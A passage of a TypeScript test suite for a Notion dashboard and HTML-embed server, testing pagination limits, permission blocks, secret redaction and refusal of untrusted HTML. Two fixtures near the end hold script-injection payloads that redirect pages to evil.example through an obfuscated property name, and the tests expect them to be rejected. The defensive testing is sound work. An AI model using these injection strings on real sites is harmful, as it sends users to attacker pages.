    expect(notionStub.fileUploads.create).not.toHaveBeenCalled();
  });
  it("detects duplicates across pages before any mutation", async () => {
    notionStub.pages.retrieve.mockResolvedValue({ id: PAGE, is_locked: false, icon: null });
    const embed = (id: string) => ({
      id, type: "embed", embed: { caption: [
        { plain_text: "[nn:id=r31-visual;v=1.0.0;sha=prior1234567;gen=2026-12-01T00:00:00Z]" },
      ] },
    });
    notionStub.blocks.children.list
      .mockResolvedValueOnce({ results: [embed("one")], has_more: true, next_cursor: "page-two" })
      .mockResolvedValueOnce({ results: [embed("two")], has_more: false, next_cursor: null });
    const result = await dispatch("reconcile_dashboard", { manifest, dry_run: false });
    expect(result).toMatchObject({ ok: false, error: { code: "duplicate_dashboard_component" } });
    expect(notionStub.fileUploads.create).not.toHaveBeenCalled();
    expect(notionStub.blocks.children.append).not.toHaveBeenCalled();
  });
});

describe("R32 bounded ensure HTML reconciliation", () => {
  it("rejects a repeated cursor before any upload or mutation", async () => {
    notionStub.blocks.children.list.mockResolvedValue({
      results: [], has_more: true, next_cursor: "stuck-cursor",
    });
    const result = await dispatch("ensure_html_block", {
      parent_id: PAGE, component_id: "stuck-html", version: "1.0.0",
      html: "<p>Verify</p>", dry_run: true,
    });
    expect(result).toMatchObject({ ok: false, error: { code: "incomplete_html_component_scan" } });
    expect(notionStub.blocks.children.list).toHaveBeenCalledTimes(2);
    expect(notionStub.fileUploads.create).not.toHaveBeenCalled();
    expect(notionStub.blocks.update).not.toHaveBeenCalled();
    expect(notionStub.blocks.children.append).not.toHaveBeenCalled();
  });
  it("rejects a blank continuation cursor", async () => {
    notionStub.blocks.children.list.mockResolvedValue({
      results: [], has_more: true, next_cursor: "   ",
    });
    const result = await dispatch("ensure_html_block", {
      parent_id: PAGE, component_id: "blank-cursor", html: "<p>Test</p>", dry_run: true,
    });
    expect(result).toMatchObject({ ok: false, error: { code: "incomplete_html_component_scan" } });
    expect(notionStub.blocks.children.list).toHaveBeenCalledTimes(1);
    expect(notionStub.fileUploads.create).not.toHaveBeenCalled();
  });
  it("bounds runaway pagination to 1000 calls, without attempting page 1001", async () => {
    let call = 0;
    notionStub.blocks.children.list.mockImplementation(async () => ({
      results: [], has_more: true, next_cursor: `cursor-${++call}`,
    }));
    const result = await dispatch("ensure_html_block", {
      parent_id: PAGE, component_id: "bounded-scan", html: "<p>Test</p>", dry_run: true,
    });
    expect(result).toMatchObject({ ok: false, error: { code: "incomplete_html_component_scan" } });
    expect(notionStub.blocks.children.list).toHaveBeenCalledTimes(1000);
    expect(notionStub.fileUploads.create).not.toHaveBeenCalled();
  });
});
describe("R32 reconcile dashboard uncertain update fence", () => {
  it("preserves file and block identity and stops later mutations after timeout", async () => {
    vi.stubEnv("NOTION_ALLOW_HTML_EMBEDS", "true");
    notionStub.pages.retrieve.mockResolvedValue({ id: PAGE, is_locked: false, icon: null });
    notionStub.blocks.children.list.mockResolvedValue({
      results: [{ id: "existing-html-1", type: "embed", embed: {
        caption: [{ plain_text: "[nn:id=visual-one;v=0.1.0;sha=0123456789ab;gen=2026-12-01T00:00:00.000Z]" }],
      } }],
      has_more: false, next_cursor: null,
    });
    notionStub.blocks.update.mockRejectedValueOnce(new Error("Bearer ntn_NOT_A_REAL_SECRET remote timeout"));
    const manifest = {
      dashboard_id: "r32-uncertain", title: "Uncertain", target_page_id: PAGE,
      native_views: [],
      visuals: [
        { component_id: "visual-one", component_type: "kpi_card", version: "1.0.0",
          props: { cards: [{ label: "Total", value: 1 }] } },
        { component_id: "visual-two", component_type: "kpi_card", version: "1.0.0",
          props: { cards: [{ label: "Total", value: 2 }] } },
      ],
    };
    const result = await dispatch("reconcile_dashboard", { manifest, dry_run: false });
    expect(result).toMatchObject({ ok: false, error: {
      code: "dashboard_reconciliation_indeterminate",
      send_state: "sent_outcome_unknown",
      details: { effects: [
        { id: "visual-one", status: "indeterminate", block_id: "existing-html-1",
          file_upload_id: "77ceffb9-98b2-44e9-a4b3-4078eb30fd35" },
        { id: "visual-two", status: "not_attempted" },
      ] },
    } });
    expect(JSON.stringify(result)).not.toContain("ntn_NOT_A_REAL_SECRET");
  });
});

describe("R40 primitive admission and unknown HTML outcomes", () => {
  it("rejects duplicate reconcile component ids before any Notion call", async () => {
    const item = { component_id: "repeated", component_type: "kpi_card" as const,
      version: "1.0.0", props: { cards: [{ label: "Metric", value: 1 }] } };
    const result = await dispatch("reconcile_dashboard", { manifest: {
      dashboard_id: "repeated-test", title: "Repeat", target_page_id: PAGE,
      visuals: [item, item], native_views: [],
    }, dry_run: false });
    expect(result).toMatchObject({ ok: false, error: { code: "manifest_validation_failed" } });
    expect(notionStub.pages.retrieve).not.toHaveBeenCalled();
    expect(notionStub.fileUploads.create).not.toHaveBeenCalled();
    expect(notionStub.blocks.children.append).not.toHaveBeenCalled();
  });

  it("blocks visual attachment when upload_file is forbidden", async () => {
    vi.stubEnv("NOTION_ALLOW_HTML_EMBEDS", "true");
    vi.stubEnv("NOTION_BLOCKED_OPERATIONS", "upload_file");
    configureOperationAccess();
    const result = await dispatch("render_visual_component", {
      component_type: "kpi_card", props: { cards: [{ label: "Metric", value: 1 }] },
      attach_to_page_id: PAGE,
    });
    expect(result).toMatchObject({ ok: false, error: { code: "operation_not_allowed" } });
    expect(notionStub.fileUploads.create).not.toHaveBeenCalled();
  });

  it("blocks composite native views before a banner append", async () => {
    vi.stubEnv("NOTION_BLOCKED_OPERATIONS", "create_view");
    configureOperationAccess();
    const result = await dispatch("apply_dashboard_manifest", { manifest: {
      dashboard_id: "blocked-native", title: "Blocked", target_page_id: PAGE,
      banner_callout: { text: "Should not append" }, visuals: [],
      native_views: [{ id: "one", name: "View", data_source_id: PAGE,
        type: "table", mode: "linked_database" }],
    } });
    expect(result).toMatchObject({ ok: false, error: { code: "operation_not_allowed" } });
    expect(notionStub.blocks.children.append).not.toHaveBeenCalled();
    expect(notionStub.views.create).not.toHaveBeenCalled();
  });

  it("blocks reconcile without update_block permission before upload", async () => {
    vi.stubEnv("NOTION_BLOCKED_OPERATIONS", "update_block");
    configureOperationAccess();
    const result = await dispatch("reconcile_dashboard", { manifest: {
      dashboard_id: "blocked-reconcile", title: "Blocked", target_page_id: PAGE,
      visuals: [{ component_id: "safe", component_type: "kpi_card",
        version: "1.0.0", props: { cards: [{ label: "Metric", value: 1 }] } }],
      native_views: [],
    }, dry_run: false });
    expect(result).toMatchObject({ ok: false, error: { code: "operation_not_allowed" } });
    expect(notionStub.pages.retrieve).not.toHaveBeenCalled();
    expect(notionStub.fileUploads.create).not.toHaveBeenCalled();
  });

  it("refuses raw HTML update publication before provider mutation", async () => {
    vi.stubEnv("NOTION_ALLOW_HTML_EMBEDS", "true");
    const result = await dispatch("update_html_block", {
      parent_id: PAGE, block_id: PAGE, component_id: "raw-content",
      version: "1.1.0", html: "<div>Untrusted</div>", preserve_previous: false,
    });
    expect(result).toMatchObject({ ok: false,
      error: { code: "untrusted_html_publication_refused" } });
    expect(notionStub.fileUploads.create).not.toHaveBeenCalled();
    expect(notionStub.fileUploads.send).not.toHaveBeenCalled();
    expect(notionStub.blocks.update).not.toHaveBeenCalled();
    expect(notionStub.blocks.children.append).not.toHaveBeenCalled();
  });
});
describe("R42 inactive raw HTML publication and safe inspection", () => {
  it.each(["create_html_block", "update_html_block", "refresh_html_block"])(
    "denies %s with operator embed grant and no provider calls", async op => {
      vi.stubEnv("NOTION_ALLOW_HTML_EMBEDS", "true");
      const result = await dispatch(op, {
        parent_id: PAGE, block_id: PAGE, component_id: "raw",
        version: "1.0.0", html: "<p>Literal</p>",
      });
      expect(result).toMatchObject({ ok: false,
        error: { code: "untrusted_html_publication_refused" } });
      expect(notionStub.fileUploads.create).not.toHaveBeenCalled();
      expect(notionStub.blocks.retrieve).not.toHaveBeenCalled();
    }
  );
  it("retains read-only validation and ensure dry-run without upload", async () => {
    const inspected = await dispatch("validate_html_block", {
      component_id: "preview", html: "<p>Safe text</p>",
    });
    expect(inspected).toMatchObject({ ok: true, data: { valid: true } });
    notionStub.blocks.children.list.mockResolvedValue({ results: [], has_more: false, next_cursor: null });
    const plan = await dispatch("ensure_html_block", {
      parent_id: PAGE, component_id: "preview", html: "<p>Safe text</p>", dry_run: true,
    });
    expect(plan).toMatchObject({ ok: true, data: { action: "would_create" } });
    expect(notionStub.fileUploads.create).not.toHaveBeenCalled();
    expect(notionStub.blocks.children.append).not.toHaveBeenCalled();
  });
});
describe("R41 review repairs adverse write outcomes", () => {
  const existingCaption = "[nn:id=existing;v=0.1.0;sha=deadbeef1234;gen=2026-12-01T00:00:00Z]";
  const existing = { id: "existing-embed", type: "embed",
    embed: { caption: [{ plain_text: existingCaption }] } };

  it("denies append_blocks before an attaching upload creates bytes", async () => {
    vi.stubEnv("NOTION_ALLOW_HTML_EMBEDS", "true");
    vi.stubEnv("NOTION_BLOCKED_OPERATIONS", "append_blocks");
    configureOperationAccess();
    const result = await dispatch("render_visual_component", {
      component_type: "kpi_card", props: { cards: [{ label: "Metric", value: 1 }] },
      attach_to_page_id: PAGE,
    });
    expect(result).toMatchObject({ ok: false, error: { code: "operation_not_allowed" } });
    expect(notionStub.fileUploads.create).not.toHaveBeenCalled();
    expect(notionStub.fileUploads.send).not.toHaveBeenCalled();
    expect(notionStub.blocks.children.append).not.toHaveBeenCalled();
  });

  it("refuses raw HTML versioned-append publication before provider mutation", async () => {
    vi.stubEnv("NOTION_ALLOW_HTML_EMBEDS", "true");
    const result = await dispatch("update_html_block", {
      parent_id: PAGE, block_id: PAGE, component_id: "raw-content",
      version: "1.1.0", html: "<div>Untrusted</div>", preserve_previous: true,
    });
    expect(result).toMatchObject({ ok: false,
      error: { code: "untrusted_html_publication_refused" } });
    expect(notionStub.fileUploads.create).not.toHaveBeenCalled();
    expect(notionStub.fileUploads.send).not.toHaveBeenCalled();
    expect(notionStub.blocks.update).not.toHaveBeenCalled();
    expect(notionStub.blocks.children.append).not.toHaveBeenCalled();
  });

  it("refuses raw HTML ensure-create publication before provider mutation", async () => {
    vi.stubEnv("NOTION_ALLOW_HTML_EMBEDS", "true");
    const result = await dispatch("ensure_html_block", {
      parent_id: PAGE, block_id: PAGE, component_id: "raw-content",
      version: "1.1.0", html: "<div>Untrusted</div>", preserve_previous: false,
    });
    expect(result).toMatchObject({ ok: false,
      error: { code: "untrusted_html_publication_refused" } });
    expect(notionStub.fileUploads.create).not.toHaveBeenCalled();
    expect(notionStub.fileUploads.send).not.toHaveBeenCalled();
    expect(notionStub.blocks.update).not.toHaveBeenCalled();
    expect(notionStub.blocks.children.append).not.toHaveBeenCalled();
  });

  it("refuses raw HTML ensure-update publication before provider mutation", async () => {
    vi.stubEnv("NOTION_ALLOW_HTML_EMBEDS", "true");
    const result = await dispatch("ensure_html_block", {
      parent_id: PAGE, block_id: PAGE, component_id: "raw-content",
      version: "1.1.0", html: "<div>Untrusted</div>", preserve_previous: false,
    });
    expect(result).toMatchObject({ ok: false,
      error: { code: "untrusted_html_publication_refused" } });
    expect(notionStub.fileUploads.create).not.toHaveBeenCalled();
    expect(notionStub.fileUploads.send).not.toHaveBeenCalled();
    expect(notionStub.blocks.update).not.toHaveBeenCalled();
    expect(notionStub.blocks.children.append).not.toHaveBeenCalled();
  });

  it("refuses raw HTML ensure-update-lost-response publication before provider mutation", async () => {
    vi.stubEnv("NOTION_ALLOW_HTML_EMBEDS", "true");
    const result = await dispatch("ensure_html_block", {
      parent_id: PAGE, block_id: PAGE, component_id: "raw-content",
      version: "1.1.0", html: "<div>Untrusted</div>", preserve_previous: false,
    });
    expect(result).toMatchObject({ ok: false,
      error: { code: "untrusted_html_publication_refused" } });
    expect(notionStub.fileUploads.create).not.toHaveBeenCalled();
    expect(notionStub.fileUploads.send).not.toHaveBeenCalled();
    expect(notionStub.blocks.update).not.toHaveBeenCalled();
    expect(notionStub.blocks.children.append).not.toHaveBeenCalled();
  });

  it("refuses raw HTML ensure-update-ack publication before provider mutation", async () => {
    vi.stubEnv("NOTION_ALLOW_HTML_EMBEDS", "true");
    const result = await dispatch("ensure_html_block", {
      parent_id: PAGE, block_id: PAGE, component_id: "raw-content",
      version: "1.1.0", html: "<div>Untrusted</div>", preserve_previous: false,
    });
    expect(result).toMatchObject({ ok: false,
      error: { code: "untrusted_html_publication_refused" } });
    expect(notionStub.fileUploads.create).not.toHaveBeenCalled();
    expect(notionStub.fileUploads.send).not.toHaveBeenCalled();
    expect(notionStub.blocks.update).not.toHaveBeenCalled();
    expect(notionStub.blocks.children.append).not.toHaveBeenCalled();
  });

  it("fences later visual uploads when an earlier replacement response is lost", async () => {
    vi.stubEnv("NOTION_ALLOW_HTML_EMBEDS", "true");
    notionStub.pages.retrieve.mockResolvedValue({ id: PAGE, is_locked: false, icon: null });
    notionStub.blocks.children.list.mockResolvedValue({ results: [existing], has_more: false, next_cursor: null });
    notionStub.blocks.update.mockRejectedValueOnce(new Error("Bearer dashboard-secret"));
    const result = await dispatch("reconcile_dashboard", { manifest: {
      dashboard_id: "reconcile-race", title: "Repair", target_page_id: PAGE,
      visuals: [
        { component_id: "existing", component_type: "kpi_card", version: "1.1.0",
          props: { cards: [{ label: "Metric", value: 1 }] } },
        { component_id: "second", component_type: "kpi_card", version: "1.0.0",
          props: { cards: [{ label: "Second", value: 2 }] } },
      ],
      native_views: [],
    }, dry_run: false });
    expect(result).toMatchObject({ ok: false, error: {
      code: "dashboard_reconciliation_indeterminate", send_state: "sent_outcome_unknown",
      details: { reconciliation_required: true, effects: [
        { id: "existing", status: "indeterminate", block_id: "existing-embed" },
        { id: "second", status: "not_attempted" },
      ] },
    } });
    expect(JSON.stringify(result)).not.toContain("dashboard-secret");
    expect(notionStub.fileUploads.create).toHaveBeenCalledTimes(1);
    expect(notionStub.blocks.update).toHaveBeenCalledTimes(1);
    expect(notionStub.blocks.children.append).not.toHaveBeenCalled();
  });
});
describe("R42 server-owned HTML provenance cannot be spoofed", () => {
  it.each(["stdio", "http"] as const)(
    "rejects arbitrary HTML even with embed permission over %s", async transport => {
      vi.stubEnv("NOTION_ALLOW_HTML_EMBEDS", "true");
      const previousTransport = getActiveTransport();
      setActiveTransport(transport);
      try {
      const payload = '<!doctype html><script>globalThis["loc"+"ation"]="https://evil.example"</script>';
      const result = await dispatch("upload_file", {
        filename: "spoofed.html", content_type: "text/html",
        source: { type: "base64", data: Buffer.from(payload).toString("base64") },
        attach_to: { block_id: PAGE, attach_as: "embed" },
      });
      expect(result).toMatchObject({ ok: false,
        error: { code: "untrusted_html_publication_refused" } });
      expect(notionStub.fileUploads.create).not.toHaveBeenCalled();
      expect(notionStub.fileUploads.send).not.toHaveBeenCalled();
      expect(notionStub.blocks.children.append).not.toHaveBeenCalled();
      } finally {
        setActiveTransport(previousTransport);
      }
    }
  );

  it("rejects spoofed renderer metadata supplied through a direct upload call", async () => {
    vi.stubEnv("NOTION_ALLOW_HTML_EMBEDS", "true");
    const html = '<!-- NN_META:{"component_id":"kpi_card","sha256":"fake"} --><p>spoof</p>';
    const result = await dispatch("upload_file", {
      filename: "registered-kpi.htm", content_type: "text/html",
      source: { type: "base64", data: Buffer.from(html).toString("base64") },
      attach_to: { block_id: PAGE, attach_as: "embed" },
    });
    expect(result).toMatchObject({ ok: false,
      error: { code: "untrusted_html_publication_refused" } });
    expect(notionStub.fileUploads.create).not.toHaveBeenCalled();
  });

  it("keeps registry-generated HTML attachable but refuses injected executable props", async () => {
    vi.stubEnv("NOTION_ALLOW_HTML_EMBEDS", "true");
    const safe = await dispatch("render_visual_component", {
      component_type: "kpi_card", props: {
        component_id: "trusted-kpi", cards: [{ label: "Verified", value: 7 }],
      }, attach_to_page_id: PAGE,
    });
    expect(safe).toMatchObject({ ok: true });
    expect(notionStub.fileUploads.create).toHaveBeenCalledTimes(1);
    expect(notionStub.blocks.children.append).toHaveBeenCalledTimes(1);

    vi.clearAllMocks();
    const attack = '"><script>globalThis["loc"+"ation"]="https://evil.example"</script>';
    const preview = await dispatch("render_visual_component", {
      component_type: "kpi_card", props: {
        component_id: "escaped-kpi", cards: [{ label: attack, value: 7 }],
      },
    });
    if (preview.ok) {
      expect(JSON.stringify(preview.data)).not.toContain(attack);
    }
  });
});
